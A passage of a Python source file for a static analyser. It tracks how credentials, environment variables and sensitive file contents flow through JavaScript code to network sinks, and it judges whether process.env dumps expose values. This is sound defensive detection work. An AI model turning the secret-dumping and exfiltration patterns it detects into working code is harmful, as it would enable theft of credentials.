                    param = node.child_by_field_name("parameter")
                    if param is not None:
                        for ident in _pattern_names(param):
                            self.declared[node.id].add(_text(ident))
                scope, fn = node.id, inner_fn
            if kind in _LOOP_TYPES:
                loop = node.id
            stack.extend((child, scope, fn, loop) for child in _live_children(node))

        for name, function, scope in function_bindings:
            self.functions[self._resolve(_text(name), scope)] = function
        for name, klass, scope in class_bindings:
            self.classes[self._resolve(_text(name), scope)] = klass

        self.assignments: list[_Assignment] = []
        self.by_key: defaultdict[tuple[int, str], list[int]] = defaultdict(list)
        # Statement node id -> the assignments that statement creates. Assignments created
        # on function entry (parameters) go under the function id.
        self.defs_at: defaultdict[int, list[int]] = defaultdict(list)
        self.entry_defs: defaultdict[int, list[int]] = defaultdict(list)
        for name, value, end, scope, block, loop, prop, origin, fn, member, keeps in pending:
            key = name if isinstance(name, tuple) else self._key_of(name, scope)
            if key is None:
                continue
            self.defs_at[origin.id].append(len(self.assignments))
            self._add(
                _Assignment(
                    key,
                    end,
                    value,
                    block,
                    loop,
                    prop=prop,
                    fn=fn,
                    pos=origin.start_byte,
                    member=member,
                    keeps=keeps,
                )
            )
        for ident, function_id, position in param_nodes:
            self.entry_defs[function_id].append(len(self.assignments))
            self._add(
                _Assignment(
                    (function_id, _text(ident)),
                    ident.end_byte,
                    None,
                    None,
                    param=(function_id, position),
                    fn=function_id,
                    pos=ident.start_byte,
                )
            )
        for param, scope in callback_params:
            key = self._resolve(_text(param), scope)
            self.entry_defs[scope].append(len(self.assignments))
            self._add(
                _Assignment(
                    key, param.end_byte, None, None, source=True, fn=scope, pos=param.start_byte
                )
            )

        # Call sites: function node id -> (call node, argument list) that call that
        # function.
        # A method call can have several targets (a method overridden by a subclass).
        self.call_target: dict[int, tuple] = {}
        self.sites: defaultdict[tuple[int, int], list[Any]] = defaultdict(list)
        self.called_functions: set[int] = set()
        self._shapes: dict[tuple[int, str], tuple[str, Any] | None] = {}
        self._method_cache: dict[tuple, Any] = {}
        self._subclasses: dict[int, list] | None = None
        for call in self.calls:
            args_node = call.child_by_field_name("arguments")
            args = list(args_node.named_children) if args_node is not None else []
            if call.type == "new_expression":
                # `new C(v)` passes the argument to the constructor. The result is
                # an instance, so the return summary is not used.
                self._add_sites(self._constructors(call.child_by_field_name("constructor")), args)
                continue
            callee = _unwrap(call.child_by_field_name("function"))
            if callee is not None and callee.type == "super":
                klass = _enclosing_class(call)
                parent = self._class_parent(klass) if klass is not None else None
                self._add_sites(self._constructors(parent) if parent is not None else (), args)
                continue
            targets = self._functions_at(callee)
            if targets:
                self.call_target[call.id] = targets
                self._add_sites(targets, args)
            elif callee is not None and callee.type == "member_expression":
                method = callee.child_by_field_name("property")
                receiver = callee.child_by_field_name("object")
                position = (
                    _CALLBACK_METHODS.get(_text(method).lower()) if method is not None else None
                )
                if position is None or receiver is None:
                    continue
                for arg in args:
                    for handler in self._functions_at(_unwrap(arg)):
                        self.called_functions.add(handler.id)
                        self.sites[(handler.id, position)].append(receiver)

        # Functions that other files can call (for the module summary). Parameters get
        # labels even if this file has no call to them.
        self.exported: tuple = tuple(exports(self)) if exports is not None else ()
        for function in self.exported:
            for position in range(len(_positional_params(function))):
                self.sites.setdefault((function.id, position), [])

        # Variables for which to compute per-function reaching definitions. If there is
        # only one assignment, that value reaches regardless of order.
        self._tracked: defaultdict[int, set[tuple[int, str]]] = defaultdict(set)
        for key, indexes in self.by_key.items():
            if not key[0] or key[1] == "this" or len(indexes) < 2:
                continue
            owner = self.scope_fn.get(key[0])
            if owner is not None:
                self._tracked[owner].add(key)
        self._fn_reach: dict[int, dict[int, frozenset[int]] | None] = {}

        # Only parameters that have a call site get a label. Without one, no value comes
        # in from anywhere.
        self.param_label: dict[tuple[int, int], int] = {}
        for site in self.sites:
            self.param_label[site] = len(self.param_label) + 1
        self.label_param: dict[int, tuple[int, int]] = {v: k for k, v in self.param_label.items()}
        self._collected: dict[int, tuple[list, list]] = {}
        self._reach_cache: dict[int, list[int]] = {}
        self._source_cache: dict[int, bool] = {}
        self.labels: list[frozenset[int]] = [_NO_LABELS] * len(self.assignments)
        self._reads: set[int] | None = None
        self.returns: dict[int, frozenset[int]] = {}
        self._propagate()
        self.param_tainted = self._taint_params()

    # -- Basic lookups -------------------------------------------------------------

    def _add(self, assignment: _Assignment) -> None:
        self.by_key[assignment.key].append(len(self.assignments))
        self.assignments.append(assignment)

    def _resolve(self, name: str, scope: int | None) -> tuple[int, str]:
        while scope is not None:
            if name in self.declared.get(scope, ()):
                return (scope, name)
            scope = self.scope_parent.get(scope)
        return (0, name)

    def _in_block(self, scope: int | None, block: int) -> bool:
        while scope is not None:
            if scope == block:
                return True
            scope = self.scope_parent.get(scope)
        return False

    def _key_of(self, node, scope: int | None) -> tuple[int, str] | None:
        if node.type == "this":
            return self.this_key.get(node.id)
        return self._resolve(_text(node), scope)

    def key_of(self, use) -> tuple[int, str] | None:
        """The declaration key of the name at a use site. None if the flow engine does not know the node."""

        where = self.use_at.get(use.id)
        return None if where is None else self._key_of(use, where[0])

    def _add_sites(self, targets, args) -> None:
        for target in targets:
            self.called_functions.add(target.id)
            for position, arg in enumerate(args):
                if arg.type == "spread_element":
                    break
                self.sites[(target.id, position)].append(arg)

    def _functions_at(self, node, depth: int = 0) -> tuple:
        """The functions in this file that this expression points at: a function expression, a name bound to a function, and methods
        of objects and classes made in this file (`o.m`, `this.m`, `super.m`, `C.m`). An empty tuple if unknown."""

        if node is None or depth > 4:
            return ()
        kind = node.type
        if kind in _FUNCTION_VALUE_TYPES:
            return (node,)
        if kind in ("identifier", "shorthand_property_identifier"):
            where = self.use_at.get(node.id)
            if where is None:
                return ()
            function = self.functions.get(self._resolve(_text(node), where[0]))
            return () if function is None else (function,)
        if kind != "member_expression":
            return ()
        obj = _unwrap(node.child_by_field_name("object"))
        name = _property_name(node.child_by_field_name("property"))
        if obj is None or name is None:
            return ()
        if obj.type == "this":
            owner = self.this_owner.get(obj.id)
            if owner is None:
                return ()
            key = (owner.id, "this")
            if owner.type == "object":
                return self._object_methods(owner, name, (key,), depth)
            return self._instance_methods(owner.parent, name, (key,), depth, dispatch=True)
        if obj.type == "new_expression":
            klass = self._class_at(_unwrap(obj.child_by_field_name("constructor")))
            return self._instance_methods(klass, name, (), depth)
        if obj.type == "super":
            klass = _enclosing_class(node)
            parent = self._class_parent(klass) if klass is not None else None
            return () if parent is None else self._instance_methods(parent, name, (), depth)
        if obj.type != "identifier":
            return ()
        where = self.use_at.get(obj.id)
        if where is None:
            return ()
        key = self._resolve(_text(obj), where[0])
        shape = self._shape(key)
        if shape is None:
            return ()
        form, container = shape
        if form == "object":
            return self._object_methods(container, name, (key,), depth)
        if form == "instance":
            return self._instance_methods(container, name, (key,), depth)
        return self._class_members(container, name, static=True, depth=depth) or ()

    def _constructors(self, node) -> tuple:
        klass = self._class_at(_unwrap(node)) if node is not None else None
        if klass is None:
            return ()
        memo = ("constructor", klass.id)
        if memo not in self._method_cache:
            self._method_cache[memo] = self._find_constructors(klass)
        return self._method_cache[memo]

    def _find_constructors(self, klass) -> tuple:
        for current in self._class_chain(klass):
            body = current.child_by_field_name("body")
            found = [
                member
                for member in (_named_members(body, "constructor") if body is not None else [])
                if member.type == "method_definition"
            ]
            if found:
                return tuple(found)
        return ()

    def _shape(self, key: tuple[int, str]) -> tuple[str, Any] | None:
        """What a variable is bound to: ("object", object literal), ("instance", class) or ("class", class).

        Only when the variable has a single assignment overall and its value is an object made in this file. A parameter or
        a name assigned more than once could hold anything, so None.
        """

        if key in self._shapes:
            return self._shapes[key]
        self._shapes[key] = None
        shape = None
        if key in self.classes:
            shape = ("class", self.classes[key])
        elif key not in self.params:
            whole = [
                self.assignments[i]
                for i in self.by_key.get(key, ())
                if not self.assignments[i].member
            ]
            if len(whole) == 1 and not whole[0].keeps and _direct_binding(whole[0].value):
                value = _unwrap(whole[0].value)
                if value is not None and value.type == "object":
                    shape = ("object", value)
                elif value is not None and value.type == "class":
                    shape = ("class", value)
                elif value is not None and value.type == "new_expression":
                    klass = self._class_at(_unwrap(value.child_by_field_name("constructor")))
                    if klass is not None:
                        shape = ("instance", klass)
        self._shapes[key] = shape
        return shape

    def _class_at(self, node):
        if node is None:
            return None
        if node.type in _CLASS_NODES:
            return node
        if node.type != "identifier":
            return None
        where = self.use_at.get(node.id)
        if where is None:
            return None
        return self.classes.get(self._resolve(_text(node), where[0]))

    def _class_parent(self, klass):
        for child in klass.named_children:
            if child.type == "class_heritage" and child.named_children:
                return self._class_at(_unwrap(child.named_children[0]))
        return None

    def _class_chain(self, klass) -> list:
        chain, seen = [], set()
        while klass is not None and klass.id not in seen and len(chain) < 8:
            seen.add(klass.id)
            chain.append(klass)
            klass = self._class_parent(klass)
        return chain

    def _member_functions(self, member, depth: int) -> tuple | None:
        """The function a member definition points at. None if the value is not a function."""

        if member.type == "method_definition":
            return (member,)
        if member.type == "shorthand_property_identifier":
            value = member
        else:
            field = "value" if member.type in ("pair", "field_definition") else None
            value = _unwrap(member.child_by_field_name(field)) if field else None
        functions = self._functions_at(value, depth + 1) if value is not None else ()
        return functions or None

    def _class_members(self, klass, name: str, *, static: bool, depth: int) -> tuple | None:
        """The function that member `name` of a class (including inheritance) points at. An empty tuple if there is none, None if it is not a function."""

        memo = ("class", klass.id, name, static)
        if memo not in self._method_cache:
            self._method_cache[memo] = self._find_class_members(klass, name, static, depth)
        return self._method_cache[memo]

    def _find_class_members(self, klass, name: str, static: bool, depth: int) -> tuple | None:
        for current in self._class_chain(klass):
            body = current.child_by_field_name("body")
            if body is None:
                continue
            members = [m for m in _named_members(body, name) if _is_static(m) == static]
            if not members:
                continue
            out: list = []
            for member in members:
                functions = self._member_functions(member, depth)
                if functions is None:
                    return None
                out.extend(functions)
            return tuple(out)
        return ()

    def _assigned_methods(self, keys, name: str, depth: int) -> tuple | None:
        """A method attached with `o.name = function`. None if the value is not a function or a computed property assignment exists."""

        memo = ("assigned", tuple(keys), name)
        if memo not in self._method_cache:
            self._method_cache[memo] = self._find_assigned_methods(keys, name, depth)
        return self._method_cache[memo]

    def _find_assigned_methods(self, keys, name: str, depth: int) -> tuple | None:
        out: list = []
        for key in keys:
            for i in self.by_key.get(key, ()):
                assignment = self.assignments[i]
                if not assignment.member:
                    continue
                if assignment.prop is None:
                    return None
                if assignment.prop != name:
                    continue
                functions = self._functions_at(_unwrap(assignment.value), depth + 1)
                if not functions:
                    return None
                out.extend(functions)
        return tuple(out)

    def _object_methods(self, obj, name: str, keys, depth: int) -> tuple:
        memo = ("object", obj.id, tuple(keys), name)
        if memo not in self._method_cache:
            self._method_cache[memo] = self._find_object_methods(obj, name, keys, depth)
        return self._method_cache[memo]

    def _find_object_methods(self, obj, name: str, keys, depth: int) -> tuple:
        out: list = []
        for member in _named_members(obj, name):
            functions = self._member_functions(member, depth)
            if functions is None:
                return ()
            out.extend(functions)
        assigned = self._assigned_methods((*keys, (obj.id, "this")), name, depth)
        if assigned is None:
            return ()
        return tuple(dict.fromkeys((*out, *assigned)))

    def _instance_methods(
        self, klass, name: str, keys, depth: int, *, dispatch: bool = False
    ) -> tuple:
        """The target of an instance method call. With `dispatch`, methods overridden by subclasses in this file are added."""

        if klass is None:
            return ()
        found = self._class_members(klass, name, static=False, depth=depth)
        body = klass.child_by_field_name("body")
        assigned = self._assigned_methods(
            (*keys, *(() if body is None else ((body.id, "this"),))), name, depth
        )
        if found is None or assigned is None:
            return ()
        out = [*found, *assigned]
        if dispatch:
            for other in self._subclasses_of(klass):
                other_body = other.child_by_field_name("body")
                own = (
                    [m for m in _named_members(other_body, name) if not _is_static(m)]
                    if other_body
                    else []
                )
                for member in own:
                    functions = self._member_functions(member, depth)
                    if functions is None:
                        return ()
                    out.extend(functions)
        if not found and not assigned:
            return ()
        return tuple(dict.fromkeys(out))

    def _subclasses_of(self, klass) -> list:
        """Classes in this file that inherit from `klass` directly or indirectly."""

        if self._subclasses is None:
            self._subclasses = defaultdict(list)
            for other in self.classes.values():
                for ancestor in self._class_chain(other)[1:]:
                    self._subclasses[ancestor.id].append(other)
        return self._subclasses.get(klass.id, [])

    def local_function(self, call):
        """The function in this file that this call invokes (None if there is none). It is not a sink even if its name matches a sink name."""

        targets = self.call_target.get(call.id)
        return targets[0] if targets else None

    def _function_reach(self, fn: int) -> dict[int, frozenset[int]] | None:
        """The assignments that reach each use site of one function. None above the limit, which falls back to the ordering rule."""

        if fn in self._fn_reach:
            return self._fn_reach[fn]
        tracked = self._tracked.get(fn)
        node = self.fn_nodes.get(fn)
        result = None
        if tracked and node is not None:
            try:
                result = _ReachWalk(self, fn, tracked).run(node)
            except (_WalkAbort, RecursionError):
                result = None
        self._fn_reach[fn] = result
        return result

    def _reaching(self, node, *, with_props: bool = False) -> list[int]:
        """Assignments (indexes) that can reach this use site. By default, only whole-variable assignments."""

        where = self.use_at.get(node.id)
        if where is None:
            return []
        scope, fn, loop = where
        key = self._key_of(node, scope)
        if key is None:
            return []
        indexes = [
            i for i in self.by_key.get(key, []) if with_props or self.assignments[i].prop is None
        ]
        # Variables with no declaration, global variables, and variables used from other
        # functions (closures) are not ordered.
        if not key[0] or self.scope_fn.get(key[0], key[0]) != fn:
            return indexes
        if key in self._tracked.get(fn, ()):
            reach = self._function_reach(fn)
            found = None if reach is None else reach.get(node.id)
            if found is not None:
                return [i for i in indexes if i in found]
        before = [i for i in indexes if self.assignments[i].end <= node.start_byte]
        if not before:
            return indexes
        reaching = [
            i
            for i in indexes
            if loop is not None
            and self.assignments[i].loop == loop
            and self.assignments[i].end > node.start_byte
        ]
        for index in sorted(before, key=lambda i: self.assignments[i].end, reverse=True):
            reaching.append(index)
            block = self.assignments[index].block
            if block is not None and self._in_block(scope, block):
                break
        return reaching

    def _reaching_value(self, use) -> list[int]:
        """For value tracking: includes property assignments, but a use of `o.q` is reached without counting assignments to a different property `p`."""

        cached = self._reach_cache.get(use.id)
        if cached is not None:
            return cached
        accessed: str | None = None
        parent = use.parent
        if parent is not None and parent.type in ("member_expression", "subscript_expression"):
            obj = parent.child_by_field_name("object")
            if obj is not None and obj.id == use.id:
                if parent.type == "member_expression":
                    prop = parent.child_by_field_name("property")
                    accessed = _text(prop) if prop is not None else None
                else:
                    accessed = _string_value(parent.child_by_field_name("index"))
        out = [
            i
            for i in self._reaching(use, with_props=True)
            if accessed is None
            or self.assignments[i].prop is None
            or self.assignments[i].prop == accessed
        ]
        self._reach_cache[use.id] = out
        return out

    def _uses(self, node) -> list:
        return self._collect(node)[0]

    def _collect(self, node) -> tuple[list, list]:
        """(Value-use identifiers, calls to functions in this file) of a subtree. The arguments and name of a local function call are left out of the uses
        and placed in the call-side list. The return summary decides what that call result carries."""

        cached = self._collected.get(node.id)
        if cached is not None:
            return cached
        uses, calls, stack, seen = [], [], [node], 0
        while stack and seen < 5000:
            cur = stack.pop()
            seen += 1
            if not self.descend_functions and cur.type in _NESTED_FUNCTION_TYPES:
                continue
            if cur.type == "call_expression" and cur.id in self.call_target:
                calls.append(cur)
                continue
            if cur.id in self.use_at:
                uses.append(cur)
            stack.extend(cur.children)
        self._collected[node.id] = (uses, calls)
        return uses, calls

    def _is_local_call(self, node) -> bool:
        return node.type == "call_expression" and node.id in self.call_target

    def _has_source(self, node) -> bool:
        cached = self._source_cache.get(node.id)
        if cached is None:
            try:
                found = self.is_source(node, skip=self._is_local_call)  # pyright: ignore[reportCallIssue]
            except TypeError:
                # Source detection function that does not take `skip` -- it also
                # covers arguments of local calls.
                found = self.is_source(node)
            cached = self._source_cache[node.id] = bool(found)
        return cached

    # -- Label computation --------------------------------------------------------

    def _labels_of(self, node, depth: int = 0) -> frozenset[int]:
        if node is None or depth > _MAX_LABEL_DEPTH:
            return _NO_LABELS
        out: set[int] = set()
        if self._has_source(node):
            out.add(_SOURCE_LABEL)
        uses, calls = self._collect(node)
        reads = self._reads
        for use in uses:
            for index in self._reaching_value(use):
                out.update(self.labels[index])
                if reads is not None:
                    reads.add(index)
        for call in calls:
            out.update(self._call_labels(call, depth))
        return frozenset(out)

    def _call_labels(self, call, depth: int) -> frozenset[int]:
        """Labels carried by the result of a call to a function in this file. The parameter labels of the return summary are replaced with the arguments at this call site."""

        args: list | None = None
        out: set[int] = set()
        for target in self.call_target[call.id]:
            if self._reads is not None:
                self._reads.add(-1 - target.id)
            summary = self.returns.get(target.id, _NO_LABELS)
            if not summary:
                continue
            if args is None:
                args_node = call.child_by_field_name("arguments")
                args = list(args_node.named_children) if args_node is not None else []
            for label in summary:
                param = self.label_param.get(label)
                if param is not None and param[0] == target.id:
                    if param[1] < len(args):
                        out.update(self._labels_of(args[param[1]], depth + 1))
                else:
                    out.add(label)
        return frozenset(out)

    def _propagate(self) -> None:
        bases: list[frozenset[int]] = []
        for assignment in self.assignments:
            base: set[int] = set()
            if assignment.source:
                base.add(_SOURCE_LABEL)
            if assignment.param is not None and assignment.param in self.param_label:
                base.add(self.param_label[assignment.param])
            bases.append(frozenset(base))
        returned = {
            target.id: _function_returns(target)
            for targets in (*self.call_target.values(), self.exported)
            for target in targets
        }
        # If there is no source in any assignment, return expression or call argument,
        # there is nowhere for a
        # source label to appear. A source directly in the sink argument is handled
        # separately by `carries`.
        # Most files end here.
        if not self.exported and not (
            any(assignment.source for assignment in self.assignments)
            or any(
                assignment.value is not None and self._has_source(assignment.value)
                for assignment in self.assignments
            )
            or any(self._has_source(e) for expressions in returned.values() for e in expressions)
            or any(self._has_source(arg) for args in self.sites.values() for arg in args)
        ):
            return
        # Worklist: only items that read an item whose label changed are recomputed.
        # Labels only grow.
        # An item is an assignment index (0 or more) or a function return summary (-1 -
        # function node id).
        readers: defaultdict[int, set[int]] = defaultdict(set)
        work = deque(range(len(self.assignments)))
        work.extend(-1 - function_id for function_id in returned)
        queued = set(work)
        limit = len(work) * _MAX_TAINT_ROUNDS * 2
        steps = 0
        while work and steps < limit:
            item = work.popleft()
            queued.discard(item)
            steps += 1
            if steps % 512 == 0:
                _check_flow_deadline()
            self._reads = set()
            if item >= 0:
                assignment = self.assignments[item]
                labels = bases[item]
                if assignment.value is not None:
                    labels = labels | self._labels_of(assignment.value)
                old = self.labels[item]
            else:
                labels = frozenset().union(*(self._labels_of(e) for e in returned[-1 - item]))
                old = self.returns.get(-1 - item, _NO_LABELS)
            for read in self._reads:
                readers[read].add(item)
            self._reads = None
            if labels == old:
                continue
            if item >= 0:
                self.labels[item] = labels
            else:
                self.returns[-1 - item] = labels
            for reader in readers.get(item, ()):
                if reader not in queued:
                    queued.add(reader)
                    work.append(reader)

    def _taint_params(self) -> set[int]:
        """Parameter labels for which at least one call site passes a source value."""

        tainted: set[int] = set()
        site_labels = {
            site: [self._labels_of(arg) for arg in args] for site, args in self.sites.items()
        }
        for _ in range(_MAX_TAINT_ROUNDS * 2):
            grew = False
            for site, labels_list in site_labels.items():
                label = self.param_label[site]
                if label in tainted:
                    continue
                if any(_SOURCE_LABEL in labels or labels & tainted for labels in labels_list):
                    tainted.add(label)
                    grew = True
            if not grew:
                break
        return tainted

    def label_closure(self, labels) -> set[int]:
        """If a label has a parameter label, expand it to the argument labels at the places that call that parameter."""

        out = set(labels)
        frontier = [label for label in out if label != _SOURCE_LABEL]
        while frontier:
            param = self.label_param.get(frontier.pop())
            if param is None:
                continue
            for arg in self.sites.get(param, ()):
                for label in self._labels_of(arg):
                    if label not in out:
                        out.add(label)
                        frontier.append(label)
        return out

    def _resolves(self, labels: frozenset[int]) -> bool:
        return _SOURCE_LABEL in labels or bool(labels & self.param_tainted)

    def carries(self, node) -> bool:
        """Whether this subtree carries a value from the source."""

        return self._resolves(self._labels_of(node))

    def _length_only(self, node) -> bool:
        """Is it a value computed from a length or size, or a variable assigned only such values?"""

        if _is_length_value(node):
            return True
        if node.type not in _NAME_TYPES or node.id not in self.use_at:
            return False
        values = [self.assignments[i].value for i in self._reaching(node)]
        return bool(values) and all(
            value is not None and (inner := _unwrap(value)) is not None and _is_length_value(inner)
            for value in values
        )

    def value_labels(self, node) -> frozenset[int]:
        """Same as `_labels_of`, but leaves out uses that pass through a length or size computation (`x.length`, `Buffer.byteLength(x)`).

        Used to tell where in a request a value was carried. In a `Content-Length: Buffer.byteLength(body)`
        header only the body length is carried. Whether a flow exists is still decided by `carries`. If the slot value is a variable
        holding just one object literal, that literal is examined.
        """

        node = _unwrap(node)
        if node is not None and node.type in _NAME_TYPES:
            # The shorthand property in `{ headers }` also looks at the literal
            # assigned to that name.
            values = [self.assignments[i].value for i in self._reaching(node)]
            objects = [_unwrap(v) for v in values if v is not None]
            if (
                len(values) == 1
                and objects
                and objects[0] is not None
                and objects[0].type == "object"
            ):
                node = objects[0]
        if node is None or self._length_only(node):
            return _NO_LABELS
        lengths, stack, seen = [], [node], 0
        while stack and seen < 5000:
            cur = stack.pop()
            seen += 1
            if self._length_only(cur):
                lengths.append(cur)
                continue
            stack.extend(cur.children)
        if not lengths:
            return self._labels_of(node)
        # Descends only into nodes that contain a length computation, and counts the rest
        # of the subtree as is with `_labels_of`.
        holds: set[int] = set()
        for found in lengths:
            cur = found.parent
            while cur is not None and cur.id not in holds:
                holds.add(cur.id)
                if cur.id == node.id:
                    break
                cur = cur.parent
        out: set[int] = set()
        stack = [node]
        while stack:
            cur = stack.pop()
            if cur.id not in holds:
                if not self._length_only(cur):
                    out.update(self._labels_of(cur))
                continue
            if not self.descend_functions and cur.type in _NESTED_FUNCTION_TYPES:
                continue
            if self._is_local_call(cur):
                out.update(self._labels_of(cur))
                continue
            stack.extend(cur.children)
        return frozenset(out)

    def carries_value(self, node) -> bool:
        """Same as `carries`, but a value that only passed through a length or size computation is not counted as carried (`value_labels`)."""

        return self._resolves(self.value_labels(node))

    def source_spans(self, node) -> tuple[tuple[int, int], ...]:
        """Return bounded source byte spans along the same reaching definitions."""
        spans: set[tuple[int, int]] = set()
        pending, seen = [node], set()
        while pending and len(seen) < 2048:
            current = pending.pop()
            if current.id in seen:
                continue
            seen.add(current.id)
            if len(seen) % 128 == 0:
                _check_flow_deadline()
            if self.is_source(current):
                children = [
                    child
                    for child in _live_children(current)
                    if (self.descend_functions or child.type not in _FUNCTION_SCOPE_TYPES)
                    and self.is_source(child)
                ]
                if children and not _env_property_access(current):
                    pending.extend(children)
                else:
                    spans.add((current.start_byte, current.end_byte))
            for use in self._uses(current):
                for index in self._reaching_value(use):
                    if not self._resolves(self.labels[index]):
                        continue
                    value = self.assignments[index].value
                    if value is not None:
                        pending.append(value)
        return tuple(sorted(spans))

    def tainted_names(self) -> frozenset[str]:
        return frozenset(
            assignment.key[1]
            for assignment, labels in zip(self.assignments, self.labels, strict=True)
            if self._resolves(labels)
        )

    def has_local_callers(self, function_id: int) -> bool:
        return function_id in self.called_functions


def _readfile_callback_data(node) -> list[tuple[Any, int]]:
    """The `data` parameter of `fs.readFile(path, (err, data) => ...)`. It holds the file content.

    The scope is the callback function itself. Returns (name node, callback node id).
    """

    if _sensitive_file_read(node) is None:
        return []
    fn = node.child_by_field_name("function")
    args = node.child_by_field_name("arguments")
    name = re.sub(r"\s+", "", _text(fn)).lower() if fn is not None else ""
    if name not in {"readfile", "fs.readfile"} or args is None:
        return []
    callbacks = [
        child
        for child in args.named_children[1:]
        if child.type in {"arrow_function", "function_expression"}
    ]
    if not callbacks:
        return []
    params = callbacks[-1].child_by_field_name("parameters")
    if params is None:
        return []
    names = [child for child in params.named_children if child.type == "identifier"]
    return [(names[1], callbacks[-1].id)] if len(names) >= 2 else []


@_per_tree(maxsize=4)
def _credential_index(source: str) -> _FlowIndex | None:
    tree = _tree(source)
    return None if tree is None else _FlowIndex(tree, _has_source, callback_sources=False)


@_per_tree(maxsize=4)
def _sensitive_file_index(source: str) -> _FlowIndex | None:
    tree = _tree(source)
    if tree is None:
        return None
    return _FlowIndex(tree, _has_sensitive_file_source, callback_sources=True)


@lru_cache(maxsize=4)
def _tainted_names(source: str) -> frozenset[str]:
    """Names of variables that held a credential-source value at least once (for diagnostics)."""

    index = _credential_index(source)
    return frozenset() if index is None else index.tainted_names()


def _identifiers(node) -> set[str]:
    names, stack, seen = set(), [node], 0
    while stack and seen < 5000:
        cur = stack.pop()
        seen += 1
        # A shorthand property `{d}` is a `shorthand_property_identifier`, not an
        # `identifier`.
        if cur.type in ("identifier", "shorthand_property_identifier"):
            names.add(_text(cur))
        stack.extend(cur.children)
    return names


_LENGTH_PROPERTIES = frozenset({"length", "byteLength"})
_NAME_TYPES = frozenset({"identifier", "shorthand_property_identifier"})


def _is_length_value(node) -> bool:
    """Whether the value is a computed length or size: `x.length`, `x.byteLength`, `Buffer.byteLength(x)`. Not the value itself."""

    if node.type == "member_expression":
        prop = node.child_by_field_name("property")
        return prop is not None and _text(prop) in _LENGTH_PROPERTIES
    if node.type == "call_expression":
        fn = node.child_by_field_name("function")
        return fn is not None and re.sub(r"\s+", "", _text(fn)) == "Buffer.byteLength"
    return False


# -- Does an environment variable dump use names only? ----------------------------------

_KEYS_DUMP = re.compile(r"Object\s*\.\s*keys\s*\(")
# A call that emits environment variable values. If the argument contains `process.env`, it is a
# dump that uses the values too.
_VALUE_DUMP_CALLS = frozenset(
    {"JSON.stringify", "Object.entries", "Object.values", "Object.assign"}
)
_TEST_OPERATORS = frozenset({"===", "!==", "==", "!=", "<", ">", "<=", ">="})


def _env_aliases(root) -> frozenset[str]:
    """Names that hold `process.env`: `const e = process.env` and `const { env } = process`."""

    names: set[str] = set()
    stack, seen = [root], 0
    while stack and seen < _MAX_NODES:
        node = stack.pop()
        seen += 1
        if node.type in ("variable_declarator", "assignment_expression"):
            declarator = node.type == "variable_declarator"
            target = node.child_by_field_name("name" if declarator else "left")
            value = _unwrap(node.child_by_field_name("value" if declarator else "right"))
            text = re.sub(r"\s+", "", _text(value)) if value is not None else ""
            if target is not None and target.type == "identifier" and text == "process.env":
                names.add(_text(target))
            elif target is not None and target.type == "object_pattern" and text == "process":
                for child in target.named_children:
                    if (
                        child.type == "shorthand_property_identifier_pattern"
                        and _text(child) == "env"
                    ):
                        names.add("env")
                    elif child.type == "pair_pattern" and _property_key(child) == "env":
                        renamed = child.child_by_field_name("value")
                        if renamed is not None and renamed.type == "identifier":
                            names.add(_text(renamed))
        stack.extend(node.children)
    return frozenset(names)


def _is_process_env(node, aliases: frozenset[str]) -> bool:
    node = _unwrap(node)
    if node is None:
        return False
    text = re.sub(r"\s+", "", _text(node))
    return text == "process.env" or (node.type == "identifier" and text in aliases)


def _name_uses(declarator, name: str) -> list | None:
    """The places that read `name` within the declaring function's scope. None if it could not be fully walked."""

    scope = declarator.parent
    while scope is not None and scope.type not in _FUNCTION_SCOPE_TYPES:
        scope = scope.parent
    own = declarator.child_by_field_name("name")
    uses, stack, seen = [], [scope] if scope is not None else [], 0
    while stack:
        if seen >= 5000:
            return None
        cur = stack.pop()
        seen += 1
        if cur.type in _NAME_TYPES and _text(cur) == name and cur != own:
            uses.append(cur)
        stack.extend(cur.children)
    return uses


def _value_free_use(node, depth: int = 0) -> bool:
    """Uses where the value does not leave: length or size computation, and truthiness checks (conditions, `!`, `typeof`, comparison).

    If it was put in a variable, the same holds when every place that reads that variable is such a use (followed only once).
    """

    cur, parent = node, node.parent
    while parent is not None and parent.type == "parenthesized_expression":
        cur, parent = parent, parent.parent
    if parent is None:
        return False
    kind = parent.type
    if kind == "member_expression":
        return parent.child_by_field_name("object") == cur and _is_length_value(parent)
    if kind == "arguments":
        return parent.parent is not None and _is_length_value(parent.parent)
    if kind in ("ternary_expression", "if_statement", "while_statement", "do_statement"):
        return parent.child_by_field_name("condition") == cur
    if kind in ("unary_expression", "binary_expression"):
        operator = parent.child_by_field_name("operator")
        allowed = {"!", "typeof"} if kind == "unary_expression" else _TEST_OPERATORS
        return operator is not None and _text(operator) in allowed
    if kind == "variable_declarator" and depth == 0 and parent.child_by_field_name("value") == cur:
        target = parent.child_by_field_name("name")
        if target is None or target.type != "identifier":
            return False
        uses = _name_uses(parent, _text(target))
        return uses is not None and all(_value_free_use(use, depth + 1) for use in uses)
    return False


def env_dump_keys_only(source: str, matched: str) -> bool:
    """Whether an `env-dump` match is a dump that uses environment variable **names** only: `Object.keys(process.env)`.

    It is a dump that uses the values too if anywhere in the file there is a serialization that holds values (`JSON.stringify(process.env)`,
    `Object.entries|values|assign`, `...process.env`), or if values are taken out by a computed name (`process.env[key]`, except
    where used only for length or truthiness checks). False if the syntax tree cannot be built or fully read.
    """

    if not _KEYS_DUMP.match(matched):
        return False
    tree = _tree(source)
    if tree is None:
        return False
    root = tree.root_node
    aliases = _env_aliases(root)
    stack, seen = [root], 0
    while stack:
        if seen >= _MAX_NODES:
            return False
        node = stack.pop()
        seen += 1
        kind = node.type
        if kind == "subscript_expression" and _is_process_env(
            node.child_by_field_name("object"), aliases
        ):
            index = _unwrap(node.child_by_field_name("index"))
            parent = node.parent
            written = (
                parent is not None
                and parent.type == "assignment_expression"
                and parent.child_by_field_name("left") == node
            )
            if (
                index is not None
                and index.type not in ("string", "number")
                and not written
                and not _value_free_use(node)
            ):
                return False
        elif kind == "call_expression":
            fn = node.child_by_field_name("function")
            args = node.child_by_field_name("arguments")
            if (
                fn is not None
                and args is not None
                and re.sub(r"\s+", "", _text(fn)) in _VALUE_DUMP_CALLS
                and any(_is_process_env(arg, aliases) for arg in args.named_children)
            ):
                return False
        elif kind == "spread_element" and any(
            _is_process_env(child, aliases) for child in node.named_children
        ):
            return False
        stack.extend(node.children)
    return True


@dataclass(frozen=True, slots=True)
class Flow:
    """Places where a value from a source reached a network sink."""

    sink: str
    # This is a **character index**. If a byte offset is passed as is, a non-ASCII file is cut
    # at the wrong
    # place and the evidence snippet is misaligned.
    offset: int
    sources: tuple[tuple[int, int], ...] = ()
    carried_in: tuple[str, ...] = ()
